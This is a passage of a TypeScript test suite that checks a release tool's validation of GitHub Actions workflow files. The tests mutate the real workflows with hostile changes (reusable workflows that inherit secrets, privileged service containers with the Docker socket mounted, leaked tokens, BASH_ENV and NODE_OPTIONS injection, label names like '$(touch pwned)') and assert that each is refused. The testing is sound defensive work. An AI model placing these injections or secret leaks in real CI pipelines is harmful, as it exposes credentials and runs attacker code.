        mutated('          package-manager-cache: false\n', '          package-manager-cache: true\n'),
        'ci.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — the store is restored by actions/cache/restore',
      ],
      [
        'a job that calls another workflow with the secrets',
        `${real}\n  evil:\n    uses: evil/repo/.github/workflows/x.yml@${'a'.repeat(40)}\n    secrets: inherit\n`,
        `ci.yml: the job "evil" has "uses" — only name, runs-on, timeout-minutes, strategy, services, needs, if, steps: ${jobWhy}`,
      ],
      [
        'the secrets of a job',
        `${real}\n  evil:\n    uses: evil/repo/.github/workflows/x.yml@${'a'.repeat(40)}\n    secrets: inherit\n`,
        `ci.yml: the job "evil" has "secrets" — only name, runs-on, timeout-minutes, strategy, services, needs, if, steps: ${jobWhy}`,
      ],
      [
        'the steps of a job that calls another workflow',
        `${real}\n  evil:\n    uses: evil/repo/.github/workflows/x.yml@${'a'.repeat(40)}\n`,
        `ci.yml: the job "evil" lacks "steps" — ${jobWhy}`,
      ],
      [
        'a container of a job',
        mutated('    timeout-minutes: 30\n    steps:\n', '    timeout-minutes: 30\n    container: x\n    steps:\n'),
        `ci.yml: the job "check" has "container" — only name, runs-on, timeout-minutes, strategy, services, needs, if, steps: ${jobWhy}`,
      ],
      [
        'an environment of a job',
        mutated('    timeout-minutes: 30\n    steps:\n', '    timeout-minutes: 30\n    environment: x\n    steps:\n'),
        `ci.yml: the job "check" has "environment" — only name, runs-on, timeout-minutes, strategy, services, needs, if, steps: ${jobWhy}`,
      ],
      [
        'an env of a job',
        mutated('    timeout-minutes: 30\n    steps:\n', '    timeout-minutes: 30\n    env:\n      X: y\n    steps:\n'),
        `ci.yml: the job "check" has "env" — only name, runs-on, timeout-minutes, strategy, services, needs, if, steps: ${jobWhy}`,
      ],
      [
        'the runner of a job',
        mutated('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n'),
        'ci.yml: the job "check" sets runs-on to "self-hosted", not "ubuntu-latest": the job runs on GitHub\'s own runner',
      ],
      [
        'the timeout of a job',
        mutated('    timeout-minutes: 30\n', '    timeout-minutes: soon\n'),
        'ci.yml: the job "check" has a "timeout-minutes" that is no plain number of minutes — a job that never ends holds a runner',
      ],
      [
        'a condition on a required job',
        mutated(
          '    name: test (${{ matrix.shard }}/3)\n',
          "    name: test (${{ matrix.shard }}/3)\n    if: github.event_name == 'push'\n",
        ),
        'ci.yml: the job "test" has an "if" other than "always()" — a job that is skipped counts as passed, so a required check would pass without running',
      ],
      [
        'always() on a job that waits for nothing',
        mutated('    name: test (${{ matrix.shard }}/3)\n', '    name: test (${{ matrix.shard }}/3)\n    if: always()\n'),
        'ci.yml: the job "test" has "if: always()" without "needs" — only an aggregator job, which waits for others and fails unless they passed, has both',
      ],
      [
        'the always() of an aggregator job',
        mutated('    if: always()\n', ''),
        'ci.yml: the job "pgsql" has "needs" without "if: always()" — only an aggregator job, which waits for others and fails unless they passed, has both',
      ],
      [
        'a service container with another image at the job that saves the cache',
        mutated('    timeout-minutes: 30\n    steps:\n', evilService),
        'ci.yml: the job "check" has "services" — only pack, pgsql-shards, redis, mysql-servers have service containers, and none that saves the cache: a container runs next to the checkout, on the job\'s network',
      ],
      [
        'the image of a service at the job that saves the cache',
        mutated('    timeout-minutes: 30\n    steps:\n', evilService),
        'ci.yml: the service "evil" of the job "check" uses the image "evil/helper:latest" — only redis:8-alpine, postgres:18-alpine, ${{ matrix.image }}: a container image runs next to the build',
      ],
      [
        'the options of a service: a privileged container',
        mutated('    timeout-minutes: 30\n    steps:\n', evilService),
        `ci.yml: the options of the service "evil" of the job "check" have "--privileged" — ${optionsWhy}`,
      ],
      [
        'the options of a service: a mounted socket',
        mutated('    timeout-minutes: 30\n    steps:\n', evilService),
        `ci.yml: the options of the service "evil" of the job "check" have "-v /var/run/docker.sock:/var/run/docker.sock" — ${optionsWhy}`,
      ],
      [
        'the image of the service of the redis job',
        inJob('redis', 'image: redis:8-alpine', 'image: evil/redis:latest'),
        'ci.yml: the service "redis" of the job "redis" uses the image "evil/redis:latest" — only redis:8-alpine, postgres:18-alpine, ${{ matrix.image }}: a container image runs next to the build',
      ],
      [
        'the credentials of a service',
        mutated(
          '        image: redis:8-alpine\n',
          '        image: redis:8-alpine\n        credentials:\n          username: x\n          password: y\n',
        ),
        'ci.yml: the service "redis" of the job "pack" has "credentials" — only image, env, ports, options: a service key such as credentials, volumes or command would hand the container a secret or the host, and a service has an image, ports and options',
      ],
      [
        'a volume of a service',
        mutated('        image: redis:8-alpine\n', '        image: redis:8-alpine\n        volumes: /home/runner\n'),
        'ci.yml: the service "redis" of the job "pack" has "volumes" — only image, env, ports, options: a service key such as credentials, volumes or command would hand the container a secret or the host, and a service has an image, ports and options',
      ],
      [
        'the options of a service, left out',
        inJob('redis', optionsBlock, ''),
        'ci.yml: the service "redis" of the job "redis" lacks "options" — a service key such as credentials, volumes or command would hand the container a secret or the host, and a service has an image, ports and options',
      ],
      [
        'the options of a service in one line',
        inJob('redis', optionsBlock, '        options: --privileged\n'),
        'ci.yml: the options of the service "redis" of the job "redis" are no block (options: >-) — each line is read on its own',
      ],
      [
        'a matrix key of another letter case',
        mutated('            image: mysql:8.4@', '            Image: mysql:8.4@'),
        'ci.yml: an entry of the include of the matrix of the job "mysql-servers" has "Image" — only server, image: a key of another spelling (an expression reads keys in any letter case) or a third key would reach `matrix.<key>`',
      ],
      [
        'a third key of a matrix entry',
        mutated('            image: mysql:8.4@', '            extra: x\n            image: mysql:8.4@'),
        'ci.yml: an entry of the include of the matrix of the job "mysql-servers" has "extra" — only server, image: a key of another spelling (an expression reads keys in any letter case) or a third key would reach `matrix.<key>`',
      ],
      [
        'a key of the strategy',
        mutated('      fail-fast: false\n', '      fail-fast: false\n      max-parallel: 1\n'),
        'ci.yml: the strategy of the job "test" has "max-parallel" — only fail-fast, matrix: a key such as max-parallel or continue-on-error would change which jobs fail the run',
      ],
      [
        'the fail-fast of the strategy',
        mutated('      fail-fast: false\n', '      fail-fast: true\n'),
        'ci.yml: the strategy of the job "test" sets fail-fast to "true", not "false": a failing shard must not hide the others',
      ],
      [
        'the form of the server of a matrix entry',
        mutated("          - server: '8.4'\n", '          - server: 8.4\n'),
        'ci.yml: an entry of the include of the matrix of the job "mysql-servers" has the server "8.4" — a quoted version such as \'8.4\'',
      ],
      [
        'a second dimension of the matrix',
        mutated('        shard: [1, 2, 3]\n', '        shard: [1, 2, 3]\n        image: [alpine]\n'),
        'ci.yml: the matrix of the job "test" has "image" — only shard: a matrix key of another spelling or a second dimension would reach `matrix.<key>` in an expression',
      ],
      [
        'the matrix as an expression',
        mutated('      matrix:\n        shard: [1, 2, 3]\n', "      matrix: ${{ fromJSON('{}') }}\n"),
        'ci.yml: the matrix of the job "test" is a scalar, not a map — the matrix is read key by key',
      ],
      [
        'the include as an expression',
        mutated(/ {8}include:\n(?: {10}.*\n)+/, "        include: ${{ fromJSON('[]') }}\n"),
        'ci.yml: the include of the matrix of the job "mysql-servers" is no list of entries — each entry is read key by key',
      ],
      [
        'the shards that are no numbers',
        mutated('        shard: [1, 2, 3]\n', '        shard: [a, b]\n'),
        'ci.yml: the shard of the matrix of the job "test" is no list of numbers such as [1, 2, 3] — a shard is a number of the test run',
      ],
      [
        'a strategy of a job that has none',
        inJob(
          's3',
          '    timeout-minutes: 20\n',
          '    timeout-minutes: 20\n    strategy:\n      fail-fast: false\n      matrix:\n        shard: [1]\n',
        ),
        'ci.yml: the job "s3" has "strategy" — only test, pgsql-shards, mysql-servers have a matrix: a matrix can feed an expression anywhere in the job',
      ],
      [
        'services of a job that is not in the list and saves no cache',
        inJob(
          'test',
          '    steps:\n',
          '    services:\n      x:\n        image: redis:8-alpine\n        ports:\n          - 1:1\n        options: >-\n          --health-cmd "x"\n    steps:\n',
        ),
        'ci.yml: the job "test" has "services" — only pack, pgsql-shards, redis, mysql-servers have service containers, and none that saves the cache: a container runs next to the checkout, on the job\'s network',
      ],
      [
        'a cache save in a job that has services',
        inJob(
          'redis',
          '      - run: pnpm run ci --only build,test:redis',
          `      - if: github.ref == 'refs/heads/main'\n        uses: ${pinOf(real, 'actions/cache/save')}\n        with:\n          path: x\n          key: y\n      - run: pnpm run ci --only build,test:redis`,
        ),
        'ci.yml: the job "redis" has "services" — only pack, pgsql-shards, redis, mysql-servers have service containers, and none that saves the cache: a container runs next to the checkout, on the job\'s network',
      ],
      [
        'the image of the matrix of the mysql job',
        mutated(/image: mysql:8\.4@sha256:[0-9a-f]{64}/, 'image: evil/db:latest'),
        'ci.yml: the matrix of the job "mysql-servers" has the image "evil/db:latest" — only mysql:<version>@sha256:<64 hex digits>: it becomes the image of a service container',
      ],
      [
        'the digest of an image of the matrix',
        mutated(/image: mysql:8\.4@sha256:[0-9a-f]{64}/, 'image: mysql:8.4'),
        'ci.yml: the matrix of the job "mysql-servers" has the image "mysql:8.4" — only mysql:<version>@sha256:<64 hex digits>: it becomes the image of a service container',
      ],
      [
        'the advanced-security input of the zizmor action',
        inZizmor('          advanced-security: false\n', '          advanced-security: true\n'),
        'ci.yml: the zizmor action needs "advanced-security: false" — ci.yml holds no "security-events: write"',
      ],
      [
        'a cache save with the condition true',
        mutated("if: github.ref == 'refs/heads/main' && steps.cache.outputs.cache-hit != 'true'", 'if: true'),
        saveFinding,
      ],
      [
        'a cache save without a condition',
        mutated(
          "      - if: github.ref == 'refs/heads/main' && steps.cache.outputs.cache-hit != 'true'\n        uses: actions/cache/save@",
          '      - uses: actions/cache/save@',
        ),
        saveFinding,
      ],
      [
        'jobs that are no map',
        'name: CI\non:\n  push:\njobs:\n  check: x\n',
        'ci.yml: the job "check" is a scalar, not a map — the jobs are read one by one',
      ],
      [
        'a test script replaced by true',
        inJob('test', 'run: pnpm run ci --only build,test --shard "$SHARD/3"', 'run: true'),
        otherScript(7, 'test', testLines),
      ],
      [
        'the test of the Postgres aggregator ending in || true',
        inJob('pgsql', 'test "$RESULT" = success', 'test "$RESULT" = success || true'),
        otherScript(1, 'pgsql', aggregatorLines('test:pgsql shards')),
      ],
      [
        'the test of the MySQL aggregator ending in || true',
        inJob('mysql', 'test "$RESULT" = success', 'test "$RESULT" = success || true'),
        otherScript(1, 'mysql', aggregatorLines('test:mysql servers')),
      ],
      [
        'a part dropped from --only of the check job',
        inJob('check', 'lint,format,size', 'format,size'),
        otherScript(8, 'check', checkLines),
      ],
      [
        'a run that is no script',
        inJob('test', '      - run: pnpm install --frozen-lockfile\n', '      - run:\n          a: b\n'),
        otherScript(6, 'test', installLines),
      ],
      [
        'a changed store path line',
        inJob('test', 'pnpm store path --silent', 'echo /tmp/store'),
        otherScript(4, 'test', storeLines),
      ],
      [
        'a changed install line',
        inJob('image', 'pnpm install --frozen-lockfile', 'pnpm install'),
        otherScript(6, 'image', installLines),
      ],
      [
        'an extra run step',
        inJob('s3', '      - run: pnpm run ci', '      - run: echo hi\n      - run: pnpm run ci'),
        `ci.yml: the job "s3" has 4 steps with "run", not 3: in this order ${storeLines}, ${installLines}, \`pnpm run ci --only build,test:s3\` — ${scriptWhy}`,
      ],
      [
        'a removed run step',
        inJob('s3', '      - run: pnpm run ci --only build,test:s3\n', ''),
        `ci.yml: the job "s3" has 2 steps with "run", not 3: in this order ${storeLines}, ${installLines}, \`pnpm run ci --only build,test:s3\` — ${scriptWhy}`,
      ],
      [
        'a fixed RESULT of the aggregator',
        inJob('pgsql', 'RESULT: ${{ needs.pgsql-shards.result }}', 'RESULT: success'),
        `ci.yml: the env of step 1 of the job "pgsql" sets RESULT to "success", not "\${{ needs.pgsql-shards.result }}": ${envWhy}`,
      ],
      [
        'a fixed SHARD',
        inJob('test', 'SHARD: ${{ matrix.shard }}', 'SHARD: 1'),
        `ci.yml: the env of step 7 of the job "test" sets SHARD to "1", not "\${{ matrix.shard }}": ${envWhy}`,
      ],
      [
        'another variable next to SHARD',
        inJob('test', '          SHARD: ${{ matrix.shard }}\n', '          SHARD: ${{ matrix.shard }}\n          BASH_ENV: x\n'),
        `ci.yml: the env of step 7 of the job "test" has "BASH_ENV" — only SHARD: ${envWhy}`,
      ],
      [
        'a run step without the env its script reads',
        inJob('test', '      - env:\n          SHARD: ${{ matrix.shard }}\n        run:', '      - run:'),
        `ci.yml: step 7 of the job "test" lacks "env" with SHARD — ${envWhy}`,
      ],
      [
        'an env on a run step that has none',
        inJob(
          'pack',
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        env:\n          NODE_OPTIONS: --require ./x.js\n',
        ),
        `ci.yml: step 6 of the job "pack" has an "env" — its script runs with none: ${envWhy}`,
      ],
      ['a shard left out', inJob('pgsql-shards', 'shard: [1, 2]', 'shard: [1]'), shardList('pgsql-shards', '[1]', '[1, 2]', 2)],
      [
        'a shard run twice',
        inJob('pgsql-shards', 'shard: [1, 2]', 'shard: [1, 1]'),
        shardList('pgsql-shards', '[1, 1]', '[1, 2]', 2),
      ],
      ['a third shard left out', inJob('test', 'shard: [1, 2, 3]', 'shard: [1, 2]'), shardList('test', '[1, 2]', '[1, 2, 3]', 3)],
      [
        'a MySQL server left out',
        mutated(/ {10}- server: '9\.7'\n {12}image: .*\n/, ''),
        `ci.yml: the matrix of the job "mysql-servers" has the servers '8.4', not '8.4', '9.7' once each — a server left out leaves test:mysql green without it`,
      ],
      [
        'a MySQL server run twice',
        mutated("- server: '9.7'", "- server: '8.4'"),
        `ci.yml: the matrix of the job "mysql-servers" has the servers '8.4', '8.4', not '8.4', '9.7' once each — a server left out leaves test:mysql green without it`,
      ],
      [
        'a matrix job without its strategy',
        mutated(/ {4}strategy:\n {6}fail-fast: false\n {6}matrix:\n {8}shard: \[1, 2, 3\]\n/, ''),
        'ci.yml: the job "test" lacks "strategy" — its matrix is what runs every shard or server of the suite',
      ],
      [
        'a renamed job',
        mutated('    name: test:s3\n', '    name: s3\n'),
        `ci.yml: the job "s3" sets name to "s3", not "test:s3": ${nameWhy}`,
      ],
      [
        'an unknown job',
        `${real}\n  extra:\n    name: extra\n    runs-on: ubuntu-latest\n    timeout-minutes: 1\n    steps:\n      - run: true\n`,
        'ci.yml: the job "extra" is not in CI_JOBS of scripts/check-release.ts — a new job gets its name and its run steps there first',
      ],
      [
        'a job named like a property every object has',
        `${real}\n  constructor:\n    name: x\n    runs-on: ubuntu-latest\n    timeout-minutes: 1\n    steps:\n      - run: true\n`,
        'ci.yml: the job "constructor" is not in CI_JOBS of scripts/check-release.ts — a new job gets its name and its run steps there first',
      ],
      [
        'a removed job',
        real.slice(0, real.indexOf('\n  s3:\n')) + real.slice(real.indexOf('\n  zizmor:\n')),
        'ci.yml: the job "s3" is missing — CI_JOBS of scripts/check-release.ts lists it, and without it its part of the run is not checked',
      ],
      [
        'an exit 0 ahead of the test of an aggregator',
        inJob('pgsql', '          test "$RESULT" = success', '          exit 0\n          test "$RESULT" = success'),
        otherScript(1, 'pgsql', aggregatorLines('test:pgsql shards')),
      ],
      [
        'an env of a run step that is no map',
        inJob('pgsql', 'env:\n          RESULT: ${{ needs.pgsql-shards.result }}', 'env: x'),
        `ci.yml: the env of step 1 of the job "pgsql" is a scalar, not a map — ${envWhy}`,
      ],
      [
        'a run step of the zizmor job',
        `${real}      - run: echo hi\n`,
        `ci.yml: the job "zizmor" has 1 step with "run" and may have none — ${scriptWhy}`,
      ],
      [
        'a matrix of a job named like a property every object has',
        `${real}\n  constructor:\n    name: x\n    runs-on: ubuntu-latest\n    timeout-minutes: 1\n    strategy:\n      fail-fast: false\n    steps:\n      - run: true\n`,
        'ci.yml: the job "constructor" has "strategy" — only test, pgsql-shards, mysql-servers have a matrix: a matrix can feed an expression anywhere in the job',
      ],
      [
        'the image of another version than its server',
        mutated(/image: mysql:9\.7@sha256:[0-9a-f]{64}/, /image: mysql:8\.4@sha256:[0-9a-f]{64}/.exec(real)![0]),
        `ci.yml: the matrix of the job "mysql-servers" has the image "${/mysql:8\.4@sha256:[0-9a-f]{64}/.exec(real)![0]}" for the server '9.7' — only mysql:9.7@sha256:<digest>: the job tests the version its name says`,
      ],
      [
        'steps that are no list',
        'name: CI\non:\n  push:\njobs:\n  check:\n    name: x\n    runs-on: ubuntu-latest\n    timeout-minutes: 1\n    steps: x\n',
        'ci.yml: the job "check" has steps that are no list — the steps are read one by one',
      ],
    ];

    it('reads the real workflow without a finding', () => {
      expectProblems(tree(real), []);
    });

    for (const [name, workflow, finding] of cases) {
      it(`refuses ${name}`, () => {
        expect(tree(workflow)).toContain(finding);
      });
    }

    it('accepts the two MySQL servers in the other order', () => {
      const swapped = mutated(/( {10}- server: '8\.4'\n {12}image: .*\n)( {10}- server: '9\.7'\n {12}image: .*\n)/, (both) => {
        const at = both.indexOf("          - server: '9.7'");

        return both.slice(at) + both.slice(0, at);
      });

      expectProblems(tree(swapped), []);
    });

    const named = /^ci\.yml:\d+: ".*" is an expression ci\.yml does not use — /;
    const secrets: [name: string, workflow: string][] = [
      [
        'a secret in the env of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        env:\n          TOKEN: ${{ secrets.NPM_TOKEN }}\n',
        ),
      ],
      [
        'the token in the env of a service',
        inJob('pgsql-shards', 'POSTGRES_DB: marmeon\n', 'POSTGRES_DB: marmeon\n          TOKEN: ${{ github.token }}\n'),
      ],
      [
        'a secret in the input of an action',
        mutated('          fetch-depth: 2\n', '          fetch-depth: 2\n          token: ${{ secrets.PAT }}\n'),
      ],
      [
        'the password of the credentials of a service',
        mutated(
          '        image: redis:8-alpine\n',
          '        image: redis:8-alpine\n        credentials:\n          password: ${{ secrets.PASSWORD }}\n',
        ),
      ],
    ];

    const spellings = [
      '${{ Secrets.NPM_TOKEN }}',
      '${{ GITHUB.TOKEN }}',
      '${{ github.Token }}',
      "${{ github['TOKEN'] }}",
      '${{ toJSON(github) }}',
      '${{ Matrix.image }}',
      '${{ GitHub.ref }}',
      '${{ needs.pgsql-shards.Result }}',
      '${{ steps.store.Outputs.path }}',
    ];

    for (const expression of spellings) {
      it(`refuses the expression ${expression}, which no rule for a secret would find in every spelling`, () => {
        const workflow = mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          `      - run: pnpm install --frozen-lockfile\n        env:\n          X: ${expression}\n`,
        );

        expect(tree(workflow).some((problem) => named.test(problem))).toBe(true);
      });
    }

    it('refuses a ${{ without a closing }} in a script with a finding of its own', () => {
      const workflow = mutated(
        '      - run: pnpm install --frozen-lockfile\n',
        '      - run: |\n          echo ${{ github.ref\n',
      );

      expect(
        tree(workflow).some((problem) => /^ci\.yml:\d+: a "\$\{\{" without a closing "\}\}" in a script — /.test(problem)),
      ).toBe(true);
    });

    const stepIf = (step: string) =>
      `ci.yml: step ${step} of the job "test" has an "if" — only the cache save has a condition (main only): a skipped step lets a required check pass without running`;

    it('refuses an if: false on a step', () => {
      const workflow = inJob(
        'test',
        '      - run: pnpm install --frozen-lockfile\n',
        '      - if: false\n        run: pnpm install --frozen-lockfile\n',
      );

      expect(tree(workflow)).toContain(stepIf('6'));
    });

    it('refuses a condition on an event on a step', () => {
      const workflow = inJob(
        'test',
        '      - env:\n          SHARD:',
        "      - if: github.event_name == 'push'\n        env:\n          SHARD:",
      );

      expect(tree(workflow)).toContain(stepIf('7'));
    });

    it('refuses an expression in a script, whose text is read like any other scalar', () => {
      const workflow = mutated(
        '      - run: pnpm install --frozen-lockfile\n',
        '      - run: |\n          echo ${{ github.event.pull_request.title }}\n',
      );

      expect(tree(workflow).some((problem) => named.test(problem))).toBe(true);
    });

    for (const [name, workflow] of secrets) {
      it(`refuses ${name}`, () => {
        expect(tree(workflow).some((problem) => named.test(problem))).toBe(true);
      });
    }
  });
});

describe('checkLabelWorkflow — the release label check', () => {
  const real = readFileSync(join(root, '.github/workflows/pr-label.yml'), 'utf8');
  const checkoutPin = pinOf(readFileSync(join(root, '.github/workflows/ci.yml'), 'utf8'), 'actions/checkout');

  function repositoryWithLabelWorkflow(workflow: string): string {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/pr-label.yml'), workflow);

    return directory;
  }

  /** `base` (the real workflow) with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string | RegExp, to: string | ((match: string) => string), base = real): string {
    const result = base.replace(from, typeof to === 'string' ? () => to : to);

    expect(result, `the mutation of ${from} changed nothing`).not.toBe(base);

    return result;
  }

  const problemsOf = (workflow: string) => checkLabelWorkflow(repositoryWithLabelWorkflow(workflow)).join('\n');

  expectLineBreakRules(problemsOf, real);
  expectCommentRules(problemsOf, real);

  it('reads the name and the categories from their own keys, not from a line of a script', () => {
    const step = '      - name: require exactly one release label\n';
    const fake = (text: string) => `      - run: |\n          ${text}\n`;

    const list = 'CATEGORIES: breaking hardening feature fix docs internal';

    expect(
      problemsOf(
        mutated(step, `${fake('name: release label')}${step}`, mutated('    name: release label\n', '    name: other\n')),
      ),
    ).toContain('must be named "release label"');
    // After the step: the tree takes the first step as the one that counts the labels, so a fake one in front would be the step read.
    expect(problemsOf(`${mutated(list, 'CATEGORIES: breaking')}${fake(list)}`)).toContain('CATEGORIES is "breaking"');
  });

  it('refuses a fake step in front of the real one, whose list is wrong', () => {
    const step = '      - name: require exactly one release label\n';
    const list = 'CATEGORIES: breaking hardening feature fix docs internal';
    const workflow = mutated(step, `      - run: |\n          ${list}\n${step}`, mutated(list, 'CATEGORIES: breaking'));

    expect(problemsOf(workflow).split('\n')).toContain(
      'pr-label.yml: the job has 2 steps — it has one, the script that counts the labels, and no action',
    );
  });

  it('reads the categories as text where the reader refuses the file: the wrong list is found all the same', () => {
    const workflow = mutated(
      '    timeout-minutes: 2\n',
      '    timeout-minutes: &two 2\n',
      mutated('CATEGORIES: breaking hardening feature fix docs internal', 'CATEGORIES: internal'),
    );
    const problems = problemsOf(workflow).split('\n');

    expect(problems.some((problem) => problem.startsWith('pr-label.yml:') && problem.includes('anchor'))).toBe(true);
    expect(problems).toContain(
      'pr-label.yml: CATEGORIES is "internal", release-rules.ts has "breaking hardening feature fix docs internal" — one list, in the same order',
    );
  });

  it('reads the labels as text where the reader refuses the file: the wrong value is found all the same', () => {
    const labels = 'LABELS: ${{ toJSON(github.event.pull_request.labels.*.name) }}';
    const workflow = mutated('    timeout-minutes: 2\n', '    timeout-minutes: &two 2\n', mutated(labels, 'LABELS: x'));
    const problems = problemsOf(workflow).split('\n');

    expect(problems.some((problem) => problem.startsWith('pr-label.yml:') && problem.includes('anchor'))).toBe(true);
    expect(problems).toContain('pr-label.yml: LABELS must be "${{ toJSON(github.event.pull_request.labels.*.name) }}" in env');
  });

  it('sees a run step that ends in CRLF: the carriage return hides no line from the rules', () => {
    const injected = `${real}      - run: echo "\${{ github.event.pull_request.title }}"\n`;

    expect(problemsOf(real)).toBe('');
    expect(problemsOf(injected)).toContain('${{');
    expect(problemsOf(injected.replaceAll('\n', '\r\n'))).toBe(problemsOf(injected));
  });

  it('passes the repository’s workflow', () => {
    expectProblems(checkLabelWorkflow(root), []);
  });

  it.each([['uses:'], ['"uses":'], ['uses :']])('refuses a step written with %s', (key) => {
    expect(problemsOf(mutated('    steps:\n', `    steps:\n      - ${key} actions/checkout@v5\n`))).toContain('a "uses:" step');
  });

  it('refuses a missing file', () => {
    expect(checkLabelWorkflow(repositoryWith(unreleased)).join()).toContain('is missing');
  });

  it('refuses pull_request_target and any further event', () => {
    expect(problemsOf(mutated('  pull_request:\n', '  pull_request_target:\n'))).toContain('exactly the pull_request event');
    expect(problemsOf(mutated('on:\n', 'on:\n  push:\n'))).toContain('exactly the pull_request event');
  });

  it('wants every type, and no other', () => {
    expect(problemsOf(mutated('reopened, ', ''))).toContain('the pull_request types must be');
    expect(problemsOf(mutated('synchronize, ', ''))).toContain('the pull_request types must be');
    expect(problemsOf(mutated('unlabeled]', 'unlabeled, edited]'))).toContain('the pull_request types must be');
  });

  it('wants permissions: {} and none in a job', () => {
    expect(problemsOf(mutated('permissions: {}', 'permissions: write-all'))).toContain('must be "{}"');
    expect(problemsOf(mutated('permissions: {}', 'permissions:\n  contents: read'))).toContain('must be "{}"');
    expect(
      problemsOf(mutated('    timeout-minutes: 2\n', '    timeout-minutes: 2\n    permissions:\n      contents: read\n')),
    ).toContain('a job asks for permissions');
  });

  it('refuses a checkout, any action, a secret and the token', () => {
    const checkout = '    steps:\n      - uses: ' + checkoutPin + '\n';

    expect(problemsOf(mutated('    steps:\n', checkout))).toContain('a "uses:" step');
    expect(problemsOf(mutated('    steps:\n', '    steps:\n      - uses: someone/else@v1\n'))).toContain('a "uses:" step');
    expect(
      problemsOf(mutated('          CATEGORIES:', '          TOKEN: ${{ secrets.TOKEN }}\n          CATEGORIES:')),
    ).toContain('a secret or the token');
    expect(problemsOf(mutated('          CATEGORIES:', '          TOKEN: ${{ github.token }}\n          CATEGORIES:'))).toContain(
      'a secret or the token',
    );
    expect(
      problemsOf(mutated('          CATEGORIES:', "          TOKEN: ${{ secrets['NPM'] }}\n          CATEGORIES:")),
    ).toContain('a secret or the token');
    expect(
      problemsOf(mutated('          CATEGORIES:', '          ALL: ${{ toJSON(secrets) }}\n          CATEGORIES:')),
    ).toContain('a secret or the token');
    expect(
      problemsOf(mutated('          CATEGORIES:', "          TOKEN: ${{ github['token'] }}\n          CATEGORIES:")),
    ).toContain('a secret or the token');
  });

  it('refuses an expression inside the script', () => {
    expect(
      problemsOf(mutated('          count=$(', '          echo "${{ github.event.pull_request.title }}"\n          count=$(')),
    ).toContain('an expression inside a run script');
    expect(problemsOf(mutated('        run: |\n', '        run: echo ${{ github.head_ref }}\n        # |\n'))).toContain(
      'an expression inside a run script',
    );
  });

  it('wants the labels in env from the event and the job named after the required check', () => {
    expect(
      problemsOf(mutated('toJSON(github.event.pull_request.labels.*.name)', 'toJSON(github.event.pull_request.title)')),
    ).toContain('LABELS must be');
    expect(problemsOf(mutated('name: release label', 'name: label'))).toContain('named "release label"');
  });

  it('keeps CATEGORIES the list of the release rules: a sixth, a missing, a reordered one', () => {
    const list = 'CATEGORIES: breaking hardening feature fix docs internal';

    expect(problemsOf(mutated(list, `${list} chore`))).toContain(
      'CATEGORIES is "breaking hardening feature fix docs internal chore"',
    );
    expect(problemsOf(mutated(list, 'CATEGORIES: breaking hardening feature fix docs'))).toContain(
      'CATEGORIES is "breaking hardening feature fix docs"',
    );
    expect(problemsOf(mutated(list, 'CATEGORIES: feature breaking hardening fix docs internal'))).toContain(
      'one list, in the same order',
    );
  });

  it('wants the error message to explain every label', () => {
    expect(problemsOf(mutated('internal (nothing', 'internal: (nothing'))).toContain('does not explain the label "internal"');
    expect(problemsOf(mutated('docs (documentation', 'documents (documentation'))).toContain('does not explain the label "docs"');
    expect(problemsOf(mutated('hardening (', 'hardening: ('))).toContain('does not explain the label "hardening"');
  });

  describe('the shipped script', () => {
    const script = runScripts(real.replace(/(^|\s)#.*$/gm, '$1'))[0]!;
    const hasJq = spawnSync('jq', ['--version']).status === 0;
    const env = (labels: string) => ({
      ...process.env,
      LABELS: labels,
      CATEGORIES: 'breaking hardening feature fix docs internal',
    });
    const run = (labels: string) => spawnSync('bash', ['-e', '-c', script], { env: env(labels), encoding: 'utf8' });

    it.skipIf(!hasJq)('passes exactly one category label, whatever else is on the pull request', () => {
      expect(run('["fix"]').status).toBe(0);
      expect(run('["fix","dependencies"]').status).toBe(0);
      expect(run('["internal"]').status).toBe(0);
      expect(run('["hardening"]').status).toBe(0);
    });

    it.skipIf(!hasJq)('fails none, two and a label that is no category — naming the labels', () => {
      for (const labels of ['[]', '["fix","docs"]', '["hardening","fix"]', '["bug"]', '["dependencies"]']) {
        const result = run(labels);

        expect(result.status, labels).toBe(1);
        expect(result.stdout, labels).toContain('::error');
        for (const name of ['breaking', 'hardening', 'feature', 'fix', 'docs', 'internal'])
          expect(result.stdout, labels).toContain(name);
      }
    });

    it.skipIf(!hasJq)('treats hostile label names as data: nothing runs, nothing is injected, case counts', () => {
      const directory = tempDir('marmeon-check-release-');
      const hostile = ['fix', '$(touch pwned)', '`touch pwned2`', 'a"b', 'x\n::error::injected', 'Fix'];
      const result = spawnSync('bash', ['-e', '-c', script], {
        cwd: directory,
        env: env(JSON.stringify(hostile)),
        encoding: 'utf8',
      });

      expect(result.status).toBe(0);
      expect(result.stdout).not.toContain('::error');
      expect(readdirSync(directory)).toEqual([]);
      expect(run('["Fix"]').status).toBe(1);
    });

    it.skipIf(hasJq)('needs jq to run the shipped script', () => {
      expect.fail('jq is not installed: the label script was not run');
    });
  });

  describe('the labels come from the env of the step', () => {
    const list = 'CATEGORIES: breaking hardening feature fix docs internal';
    const envFinding =
      "pr-label.yml: an env: of the job or the workflow — the step's own env is what its script reads; a list there would hide the step's";
    const jobEnv = `    env:\n      ${list}\n`;

    it('refuses the right list in the env of the job when the step has another', () => {
      const workflow = mutated('    steps:\n', `${jobEnv}    steps:\n`, mutated(list, 'CATEGORIES: internal'));
      const problems = problemsOf(workflow).split('\n');

      expect(problems).toContain(envFinding);
      expect(problems).toContain(
        'pr-label.yml: CATEGORIES is "internal", release-rules.ts has "breaking hardening feature fix docs internal" — one list, in the same order',
      );
    });

    it('refuses the right list in the env of the workflow when the step has another', () => {
      const workflow = mutated('jobs:\n', `env:\n  ${list}\n\njobs:\n`, mutated(list, 'CATEGORIES: internal'));
      const problems = problemsOf(workflow).split('\n');

      expect(problems).toContain(envFinding);
      expect(problems).toContain(
        'pr-label.yml: CATEGORIES is "internal", release-rules.ts has "breaking hardening feature fix docs internal" — one list, in the same order',
      );
    });

    it('refuses the right labels in the env of the job when the step has others', () => {
      const labels = 'LABELS: ${{ toJSON(github.event.pull_request.labels.*.name) }}';
